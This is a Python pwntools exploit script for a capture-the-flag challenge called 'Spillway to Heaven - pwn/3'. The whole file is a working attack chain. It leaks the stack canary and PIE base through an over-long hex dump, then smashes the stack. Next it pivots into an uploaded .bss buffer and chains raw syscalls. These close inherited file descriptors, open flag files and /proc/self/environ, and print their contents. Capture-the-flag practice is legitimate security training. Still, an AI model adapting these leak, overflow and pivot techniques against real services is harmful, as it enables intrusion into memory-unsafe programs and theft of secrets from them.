#!/usr/bin/env python3
"""Spillway to Heaven - pwn/3

Vulnerability chain:
  1. SNAPSHOT 64 hex-dumps 64 bytes from a 32-byte stack buffer -> leaks
     stack canary, saved rbp and saved RIP (PIE base).
  2. EMERGENCY <hex> hex-decodes up to 48 bytes into a 0x20 stack buffer
     -> stack smash of saved rbp/RIP (canary known from step 1).
  3. Pivot with `leave; ret` to the UPLOAD-controlled .bss shipment buffer
     (0x4040).  Jump to 0x131b (raw-syscall body, past the key gate check)
     and chain syscalls frame-by-frame.  The remote service inherits a
     blocking fd 3, so we close fds 3..14 first; every open() then lands on
     a low fd and reads are non-blocking.
"""
import argparse
import re
import sys

from pwn import context, p64, remote, process, log

context.log_level = "info"
context.arch = "amd64"

OFF_SNAPSHOT_RET = 0x1C8C   # return address into main after `call 1745`
OFF_LEAVE_RET    = 0x1359   # leave; ret
OFF_SYSCALL_BODY = 0x131B   # mov rax,[rbp-0x18]; rdi/rsi/rdx; syscall; canary; leave;ret
BSS_BASE         = 0x4040   # shipment buffer (UPLOAD target), 0x1000 bytes

PATHS = [
    b"flag.txt",
    b"flag",
    b"/flag",
    b"/flag.txt",
    b"./flag.txt",
    b"/app/flag.txt",
    b"/app/flag",
    b"/home/ctf/flag.txt",
    b"/home/ctf/flag",
    b"/proc/self/environ",
    b"/proc/self/cmdline",
    b"/proc/self/maps",
]
CLOSE_FDS = list(range(3, 15))          # inherited fds to free (3..14)

PROBE_STR = 0xD00
STR_AREA  = 0xD20
RBUF      = 0xE00
RDLEN     = 0x100
BLOB_LEN  = 0xF00


def build_blob(base, canary):
    g = base + OFF_SYSCALL_BODY
    frames = []          # (rdx, rsi, rdi, rax)
    frames.append((6, base + BSS_BASE + PROBE_STR, 1, 1))          # write "PROBE\n"
    for fd in CLOSE_FDS:
        frames.append((0, 0, fd, 3))                               # close(fd)
    str_off = {}
    off = STR_AREA
    for p in PATHS:
        str_off[p] = off
        off += len(p) + 1
    for p in PATHS:
        frames.append((0, 0, base + BSS_BASE + str_off[p], 2))     # open(path,0,0)
    for fd in range(3, 3 + len(PATHS)):
        frames.append((RDLEN, base + BSS_BASE + RBUF, fd, 0))      # read(fd,rbuf,len)
        frames.append((RDLEN, base + BSS_BASE + RBUF, 1, 1))       # write(1,rbuf,len)
    frames.append((0, 0, 0, 60))                                   # exit(0)

    blob = bytearray(BLOB_LEN)
    blob[0x00:0x08] = p64(base + BSS_BASE + 0x40)                  # pivot frame
    blob[0x08:0x10] = p64(g)
    for i, (rdx, rsi, rdi, rax) in enumerate(frames):
        o = 0x40 * (i + 1)
        blob[o - 0x30:o - 0x28] = p64(rdx)
        blob[o - 0x28:o - 0x20] = p64(rsi)
        blob[o - 0x20:o - 0x18] = p64(rdi)
        blob[o - 0x18:o - 0x10] = p64(rax)
        blob[o - 0x10:o - 0x08] = p64(0)                           # syscall retval
        blob[o - 0x08:o - 0x00] = canary
        blob[o:o + 0x08] = p64(base + BSS_BASE + 0x40 * (i + 2))
        blob[o + 0x08:o + 0x10] = p64(g)
    blob[PROBE_STR:PROBE_STR + 6] = b"PROBE\n"
    for p, o in str_off.items():
        blob[o:o + len(p) + 1] = p + b"\x00"
    return bytes(blob)


def parse_leak(line):
    m = re.search(rb"(?:[0-9a-f]{2}){64}", line)
    if not m:
        raise ValueError("no leak line: %r" % line[:120])
    raw = bytes.fromhex(m.group(0).decode())
    return raw[40:48], int.from_bytes(raw[48:56], "little"), int.from_bytes(raw[56:64], "little")


def exploit(io):
    io.recvuntil(b"spillway> ")
    io.sendline(b"SNAPSHOT 64")
    canary, saved_rbp, saved_rip = parse_leak(io.recvline())
    base = saved_rip - OFF_SNAPSHOT_RET
    log.success("canary=%#x saved_rbp=%#x rip=%#x base=%#x",
                int.from_bytes(canary, "little"), saved_rbp, saved_rip, base)
    if base & 0xFFF:
        raise ValueError("PIE base not page aligned: %#x" % base)

    blob = build_blob(base, canary)
    assert len(blob) <= 0x1000 and len(blob) * 2 <= 8190
    io.sendline(b"UPLOAD 0 " + blob.hex().encode())
    io.recvuntil(b"uploaded", timeout=5)
    io.recvline()

    payload = b"A" * 0x18 + canary + p64(base + BSS_BASE) + p64(base + OFF_LEAVE_RET)
    assert len(payload) == 0x30
    io.sendline(b"EMERGENCY " + payload.hex().encode())
    return io.recvrepeat(8)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host")
    ap.add_argument("--port", type=int)
    ap.add_argument("--local", help="path to local binary")
    args = ap.parse_args()

    io = process([args.local]) if args.local else remote(args.host, args.port)
    data = exploit(io)
    sys.stdout.buffer.write(data)
    sys.stdout.buffer.flush()
    io.close()

    m = re.search(rb"(MPTC|LMC|HTB|flag)\{[^}\r\n]*\}", data)
    if m:
        print("[+] FLAG: %s" % m.group(0).decode())
    else:
        print("[-] no flag found in output")


if __name__ == "__main__":
    main()
